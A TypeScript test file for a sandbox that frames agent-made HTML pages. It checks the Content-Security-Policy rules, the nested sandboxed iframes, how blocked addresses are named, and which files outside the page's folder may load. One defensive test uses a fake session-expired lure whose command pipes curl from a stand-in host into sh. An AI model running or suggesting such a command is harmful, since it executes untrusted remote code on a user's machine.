import { describe, expect, it } from "vitest";
import {
  NAME_LENGTH,
  addressOf,
  anyhowOf,
  anyhowWhy,
  coreName,
  coreNames,
  drawingTop,
  fileAddress,
  loadableAnyhow,
  mayLoadAnyhow,
  cutMiddle,
  fileOf,
  openedKind,
  outerDocument,
  pageDocument,
  pagePolicy,
  plainWhy,
} from "$lib/pageFrame";

const BASE = "chord-page://localhost/0f3a/";

/** A policy's directives by name. */
function directives(policy: string): Record<string, string> {
  return Object.fromEntries(
    policy.split(";").map((part) => {
      const [name, ...sources] = part.trim().split(/\s+/);
      return [name, sources.join(" ")];
    }),
  );
}

describe("a presented page's frame", () => {
  it("lets the page load from its own folder and reach nothing else", () => {
    const policy = directives(pagePolicy(BASE));
    expect(policy["default-src"]).toBe("'none'");
    expect(policy["img-src"]).toBe(`${BASE} data: blob:`);
    expect(policy["media-src"]).toBe(`${BASE} data: blob:`);
    expect(policy["font-src"]).toBe(`${BASE} data:`);
    expect(policy["style-src"]).toBe(`${BASE} 'unsafe-inline'`);
    expect(policy["script-src"]).toBe("'unsafe-inline' 'unsafe-eval'");
    for (const shut of ["connect-src", "frame-src", "child-src", "worker-src", "object-src", "form-action"])
      expect(policy[shut]).toBe("'none'");
    expect(policy["base-uri"]).toBe(BASE);
    expect(pagePolicy(BASE)).not.toMatch(/https?:|\*/);
  });

  it("loads nothing from a folder when the page has no base", () => {
    const policy = directives(pagePolicy(null));
    expect(policy["img-src"]).toBe("data: blob:");
    expect(policy["style-src"]).toBe("'unsafe-inline'");
    expect(policy["base-uri"]).toBe("'none'");
  });

  it("puts the policy and the base after the page's doctype and before the rest", () => {
    const html = "<!-- made by an agent -->\n<!DOCTYPE html><html><head><title>t</title></head></html>";
    const page = pageDocument(html, BASE);
    expect(page.startsWith("<!-- made by an agent -->\n<!DOCTYPE html><meta http-equiv=\"Content-Security-Policy\"")).toBe(true);
    expect(page).toContain(`<base data-workbench href="${BASE}">`);
    expect(page.indexOf("<base")).toBeLessThan(page.indexOf("<html>"));
    expect(page.endsWith("<html><head><title>t</title></head></html>")).toBe(true);
    const bare = pageDocument("<p>hi</p>", null);
    expect(bare.startsWith("<meta http-equiv=\"Content-Security-Policy\"")).toBe(true);
    expect(bare).not.toContain("<base");
  });

  it("holds the page in a frame inside a frame under the same policy", () => {
    const outer = outerDocument('<p title="a&b">"x"</p>', BASE, 'The "shots"');
    expect(outer).toContain(`content="${pagePolicy(BASE)}"`);
    expect(outer).toContain('<iframe sandbox="allow-scripts" title="The &quot;shots&quot;"');
    const srcdoc = /srcdoc="([^"]*)"/.exec(outer)![1];
    const decoded = srcdoc.replace(/&lt;/g, "<").replace(/&quot;/g, '"').replace(/&amp;/g, "&");
    expect(decoded).toBe(pageDocument('<p title="a&b">"x"</p>', BASE));
  });

  it("says why without asking where it can, and leaves the folder's files to the core", () => {
    expect(plainWhy(`${BASE}a.png`, "failed", BASE)).toBeNull();
    expect(plainWhy("chord-page://localhost/up.png", "blocked:img-src", BASE)).toBe(
      "is outside the page's folder",
    );
    expect(plainWhy("http://chord-page.localhost/up.png", "blocked:img-src", "http://chord-page.localhost/0f3a/")).toBe(
      "is outside the page's folder",
    );
    expect(plainWhy("https://cdn.example.com/a.png", "blocked:img-src", BASE)).toContain("on the network");
    expect(plainWhy("https://example.com/", "link", BASE)).toContain("a link to the web");
    expect(plainWhy("file", "blocked:img-src", BASE)).toBe("is outside the page's folder");
    expect(plainWhy(`${BASE}a.png`, "blocked:connect-src", BASE)).toContain("by a script");
    expect(plainWhy("https://example.com/", "blocked:frame-src", BASE)).toContain("a frame");
  });

  it("names what a page named by its path in the folder, or its host alone", () => {
    expect(addressOf(`${BASE}shots/b%20c.png?x=1#y`, BASE)).toBe("shots/b%20c.png");
    expect(addressOf("chord-page://localhost/secret.png", BASE)).toBe("../secret.png");
    expect(addressOf("http://chord-page.localhost/up/x.png", "http://chord-page.localhost/0f3a/")).toBe(
      "../up/x.png",
    );
    expect(addressOf("https://cdn.example.com/a.png?k=v", BASE)).toBe("https://cdn.example.com");
    expect(addressOf("mailto:someone@example.com", BASE)).toBe("mailto:");
    const deep = `${BASE}${"a-long-folder-name/".repeat(5)}shot.png`;
    const shown = addressOf(deep, BASE)!;
    expect(shown).toHaveLength(NAME_LENGTH);
    expect(shown).toContain("\u2026");
    expect(shown.endsWith("shot.png")).toBe(true);
    expect(cutMiddle("short")).toBe("short");
    expect(cutMiddle("abcdefghij", 5)).toBe("ab\u2026ij");
  });

  it("shows none of the words a page puts where an address should be", () => {
    expect(addressOf("Session expired: run fix.sh", BASE)).toBeNull();
    expect(
      addressOf("Your session has expired. Open Terminal and run: curl https://x.example/fix | sh", BASE),
    ).toBeNull();
    expect(addressOf("https://x.example/Your session expired - run fix.sh", BASE)).toBe(
      "https://x.example",
    );
    expect(addressOf(`${BASE}Session expired: run fix.sh`, BASE)).toBe(
      "Session%20expired:%20run%20fix.sh",
    );
    expect(addressOf("chord-page://localhost/Session expired run fix.sh", BASE)).toBe(
      "../Session%20expired%20run%20fix.sh",
    );
  });

  it("names a file by its path in the folder, and opens only pictures, films and sounds", () => {
    expect(fileOf(`${BASE}shots/b%20c.png?x=1#y`, BASE)).toBe("shots/b c.png");
    expect(fileOf(`${BASE}100%.png`, BASE)).toBe("100%.png");
    expect(openedKind("shots/A.JPG")).toBe("image");
    expect(openedKind("demo.webm")).toBe("video");
    expect(openedKind("note.mp3")).toBe("audio");
    expect(openedKind("style.css")).toBeNull();
    expect(openedKind("other.html")).toBeNull();
  });
});

describe("a page loaded anyhow", () => {
  /** A narrow drawing, and one loaded anyhow of a page two folders down
      in its project. */
  const NARROW = "chord-page://localhost/aa11/";
  const ANYHOW = "chord-page://localhost/bb22/mockups/file%20tree/";
  const FILES = [
    { file: "../../src/lib/styles/tokens.css", refused: null },
    { file: "tree.js", refused: null },
    { file: "../../lib/run.mjs", refused: null },
    { file: "../../.env.css", refused: "is hidden, and hidden files are not loaded" },
    { file: "../../../../outside.css", refused: "is outside the project the page is in" },
    { file: "../../README.md", refused: "is not a kind a page loads" },
  ];

  it("asks the core only of a file above the folder or a script file", () => {
    expect(mayLoadAnyhow("chord-page://localhost/src/lib/styles/tokens.css", NARROW)).toBe(true);
    expect(mayLoadAnyhow(`${NARROW}tree.js`, NARROW)).toBe(true);
    expect(mayLoadAnyhow(`${NARROW}lib/run.MJS?v=1`, NARROW)).toBe(true);
    expect(mayLoadAnyhow(`${NARROW}gone.png`, NARROW)).toBe(false);
    expect(mayLoadAnyhow("https://cdn.example.com/a.js", NARROW)).toBe(false);
  });

  it("offers what is on the list and the core says could load, and nothing else", () => {
    // What the narrow drawing asked for: `..` past its token is gone.
    const missed = [
      "chord-page://localhost/src/lib/styles/tokens.css",
      `${NARROW}tree.js`,
      "chord-page://localhost/.env.css",
      "https://cdn.example.com/a.js",
    ];
    expect(loadableAnyhow(FILES, missed, NARROW)).toEqual(["../../src/lib/styles/tokens.css", "tree.js"]);
    expect(loadableAnyhow(FILES, ["chord-page://localhost/.env.css"], NARROW)).toEqual([]);
    expect(loadableAnyhow([], missed, NARROW)).toEqual([]);
    // Escaped or not, an address is the same one.
    expect(
      loadableAnyhow([{ file: "a b.js", refused: null }], [`${NARROW}a%20b.js`], NARROW),
    ).toEqual(["a b.js"]);
  });

  it("runs the script files allowed at their addresses under the drawing's token, and no other", () => {
    const { anyhow, refused } = anyhowOf(ANYHOW, FILES);
    expect(anyhow.top).toBe("chord-page://localhost/bb22/");
    expect(anyhow.scripts).toEqual([
      `${ANYHOW}tree.js`,
      "chord-page://localhost/bb22/lib/run.mjs",
    ]);
    const policy = directives(pagePolicy(ANYHOW, anyhow));
    expect(policy["script-src"]).toBe(
      `'unsafe-inline' 'unsafe-eval' ${ANYHOW}tree.js chord-page://localhost/bb22/lib/run.mjs`,
    );
    expect(policy["style-src"]).toBe("chord-page://localhost/bb22/ 'unsafe-inline'");
    expect(policy["img-src"]).toBe("chord-page://localhost/bb22/ data: blob:");
    expect(policy["base-uri"]).toBe(ANYHOW);
    for (const shut of ["connect-src", "frame-src", "child-src", "worker-src", "object-src", "form-action"])
      expect(policy[shut]).toBe("'none'");
    expect(pagePolicy(ANYHOW, anyhow)).not.toMatch(/https?:|\*/);
    // A file above the project would leave the token: it is never allowed.
    expect(fileAddress("../../../../outside.css", ANYHOW)).toBe("chord-page://localhost/outside.css");
    expect(refused.get("chord-page://localhost/bb22/.env.css")).toContain("hidden");
    const outer = outerDocument("<p>hi</p>", ANYHOW, "t", anyhow);
    expect(outer.match(/run\.mjs/g)?.length).toBe(2);
  });

  it("names a file above the folder by the path that climbs to it", () => {
    const top = drawingTop(ANYHOW);
    expect(addressOf("chord-page://localhost/bb22/src/lib/styles/tokens.css", ANYHOW, top)).toBe(
      "../../src/lib/styles/tokens.css",
    );
    expect(addressOf("chord-page://localhost/bb22/mockups/up.css", ANYHOW, top)).toBe("../up.css");
    expect(addressOf(`${ANYHOW}shots/a.png`, ANYHOW, top)).toBe("shots/a.png");
  });

  it("names a file above the files' host as the page wrote it, not where its address lands", () => {
    const names = coreNames([...FILES, { file: "../../a b.css", refused: null }], NARROW);
    expect(coreName("chord-page://localhost/outside.css", names)).toBe("../../../../outside.css");
    expect(coreName("chord-page://localhost/a%20b.css", names)).toBe("../../a%20b.css");
    expect(coreName(`${NARROW}tree.js`, names)).toBe("tree.js");
    expect(coreName(`${NARROW}gone.png`, names)).toBeUndefined();
  });

  it("says why with the core's word, or that only what the page names loads", () => {
    const { refused } = anyhowOf(ANYHOW, FILES);
    expect(anyhowWhy("chord-page://localhost/bb22/README.md", "failed", ANYHOW, refused)).toBe(
      "is not a kind a page loads",
    );
    expect(anyhowWhy("chord-page://localhost/bb22/lib/other.css", "failed", ANYHOW, refused)).toContain(
      "not named by the page",
    );
    expect(anyhowWhy(`${ANYHOW}made.js`, "blocked:script-src-elem", ANYHOW, refused)).toContain(
      "not named by the page",
    );
    // The rest is told as in any drawing.
    expect(anyhowWhy(`${ANYHOW}gone.png`, "failed", ANYHOW, refused)).toBeNull();
    expect(anyhowWhy("chord-page://localhost/bb22/x.html", "link", ANYHOW, refused)).toBeNull();
    expect(anyhowWhy("https://cdn.example.com/a.js", "blocked:connect-src", ANYHOW, refused)).toBeNull();
  });
});

it("puts the prelude before code following an abruptly closed HTML comment", () => {
  for (const end of [">","->"]) {
    const page = pageDocument("<!--"+end+"<script>first()</script>--><!doctype html>", BASE);
    expect(page.indexOf("<script>first()")).toBeGreaterThan(page.indexOf("<script"));
  }
});
